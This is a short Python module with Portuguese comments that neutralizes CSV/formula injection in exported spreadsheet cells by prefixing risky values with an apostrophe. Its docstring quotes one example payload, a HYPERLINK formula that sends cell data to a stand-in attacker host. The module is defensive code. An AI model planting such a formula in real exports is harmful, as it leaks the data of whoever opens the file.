"""Proteção contra CSV/Formula Injection em arquivos abertos no Excel.

Por quê: textos livres (motivo da autorização, nome do cliente, erros) vão para o CSV
exportado e para a planilha do SharePoint. O Excel executa como fórmula qualquer célula
iniciada por "=", "+", "-", "@", TAB ou CR — ex.: =HYPERLINK("https://atacante/?"&A2)
vaza dados de quem abrir o arquivo.
"""

from __future__ import annotations

from app.config.constants import SPREADSHEET_FORMULA_PREFIXES


def starts_like_formula(value: str) -> bool:
    return value.startswith(SPREADSHEET_FORMULA_PREFIXES)


def neutralize_formula(value: str) -> str:
    """Prefixa com apóstrofo (recomendação OWASP) para o Excel tratar a célula como texto."""
    return f"'{value}" if starts_like_formula(value) else value
